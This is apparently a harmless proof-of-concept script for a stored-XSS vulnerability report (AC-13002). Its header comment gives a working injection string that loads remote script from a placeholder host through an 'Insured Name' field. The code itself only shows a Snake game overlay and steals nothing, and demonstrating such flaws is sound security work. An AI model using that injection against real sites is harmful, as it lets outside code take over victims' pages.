/* AC-13002 stored-XSS demo payload — HARMLESS.
 * Loaded via: "><script src=//YOURHOST/game.js></script> in the Insured Name field.
 * Proves: a ~40-char field injection can pull in arbitrary external code of any size
 * that then fully owns the victim's page. This one just plays Snake. Press Esc to close. */
(function () {
  'use strict';
  if (window.__ac13002_game) { return; }      // don't double-launch
  window.__ac13002_game = true;

  var CELL = 20, COLS = 24, ROWS = 24, W = CELL * COLS, H = CELL * ROWS;

  // Full-screen overlay so it's obvious external code took over the page.
  var overlay = document.createElement('div');
  overlay.style.cssText = [
    'position:fixed', 'inset:0', 'z-index:2147483647',
    'background:rgba(8,12,20,0.94)', 'display:flex',
    'flex-direction:column', 'align-items:center', 'justify-content:center',
    'font-family:system-ui,Segoe UI,sans-serif', 'color:#e8eef6'
  ].join(';');

  var banner = document.createElement('div');
  banner.style.cssText = 'margin-bottom:12px;text-align:center;line-height:1.5';
  banner.innerHTML =
    '<div style="font-size:22px;font-weight:700;color:#ffd166">' +
      '⚠ Loaded from an external script via the Insured Name field</div>' +
    '<div style="font-size:14px;opacity:.8">AC-13002 • arrow keys / WASD to play • ' +
      'press <b>Esc</b> to close</div>';

  var scoreEl = document.createElement('div');
  scoreEl.style.cssText = 'font-size:16px;margin:8px 0;letter-spacing:.5px';

  var canvas = document.createElement('canvas');
  canvas.width = W; canvas.height = H;
  canvas.style.cssText = 'border:2px solid #2b3a52;border-radius:8px;background:#0d1522;' +
    'box-shadow:0 10px 40px rgba(0,0,0,.6)';

  var close = document.createElement('button');
  close.textContent = 'Close (Esc)';
  close.style.cssText = 'margin-top:14px;padding:8px 18px;border:0;border-radius:6px;' +
    'background:#2b6cb0;color:#fff;font-size:14px;cursor:pointer';

  overlay.appendChild(banner);
  overlay.appendChild(scoreEl);
  overlay.appendChild(canvas);
  overlay.appendChild(close);
  document.body.appendChild(overlay);

  var ctx = canvas.getContext('2d');
  var snake, dir, nextDir, food, score, dead, loop;

  function reset() {
    snake = [{ x: 8, y: 12 }, { x: 7, y: 12 }, { x: 6, y: 12 }];
    dir = { x: 1, y: 0 };
    nextDir = dir;
    score = 0;
    dead = false;
    placeFood();
  }

  function placeFood() {
    do {
      food = { x: (Math.random() * COLS) | 0, y: (Math.random() * ROWS) | 0 };
    } while (snake.some(function (s) { return s.x === food.x && s.y === food.y; }));
  }

  function step() {
    dir = nextDir;
    var head = { x: snake[0].x + dir.x, y: snake[0].y + dir.y };

    if (head.x < 0 || head.y < 0 || head.x >= COLS || head.y >= ROWS ||
        snake.some(function (s) { return s.x === head.x && s.y === head.y; })) {
      dead = true;
      return;
    }

    snake.unshift(head);
    if (head.x === food.x && head.y === food.y) {
      score += 10;
      placeFood();
    } else {
      snake.pop();
    }
  }

  function draw() {
    ctx.fillStyle = '#0d1522';
    ctx.fillRect(0, 0, W, H);

    ctx.fillStyle = '#ef476f';
    ctx.fillRect(food.x * CELL + 2, food.y * CELL + 2, CELL - 4, CELL - 4);

    snake.forEach(function (s, i) {
      ctx.fillStyle = i === 0 ? '#06d6a0' : '#1b9c7e';
      ctx.fillRect(s.x * CELL + 1, s.y * CELL + 1, CELL - 2, CELL - 2);
    });

    scoreEl.textContent = 'Score: ' + score + (dead ? '  —  game over, Space to restart' : '');

    if (dead) {
      ctx.fillStyle = 'rgba(0,0,0,.55)';
      ctx.fillRect(0, 0, W, H);
      ctx.fillStyle = '#fff';
      ctx.font = '28px system-ui,sans-serif';
      ctx.textAlign = 'center';
      ctx.fillText('GAME OVER', W / 2, H / 2 - 6);
      ctx.font = '15px system-ui,sans-serif';
      ctx.fillText('press Space to play again', W / 2, H / 2 + 24);
    }
  }

  function tick() {
    if (!dead) { step(); }
    draw();
  }

  var KEYS = {
    ArrowUp: { x: 0, y: -1 }, ArrowDown: { x: 0, y: 1 },
    ArrowLeft: { x: -1, y: 0 }, ArrowRight: { x: 1, y: 0 },
    w: { x: 0, y: -1 }, s: { x: 0, y: 1 }, a: { x: -1, y: 0 }, d: { x: 1, y: 0 }
  };

  function onKey(e) {
    if (e.key === 'Escape') { return teardown(); }
    if (e.key === ' ' && dead) { reset(); e.preventDefault(); return; }
    var nd = KEYS[e.key];
    if (!nd) { return; }
    e.preventDefault();
    if (nd.x === -dir.x && nd.y === -dir.y) { return; }   // no 180° flip
    nextDir = nd;
  }

  function teardown() {
    clearInterval(loop);
    document.removeEventListener('keydown', onKey);
    overlay.remove();
    window.__ac13002_game = false;
  }

  document.addEventListener('keydown', onKey);
  close.addEventListener('click', teardown);

  reset();
  loop = setInterval(tick, 90);
})();
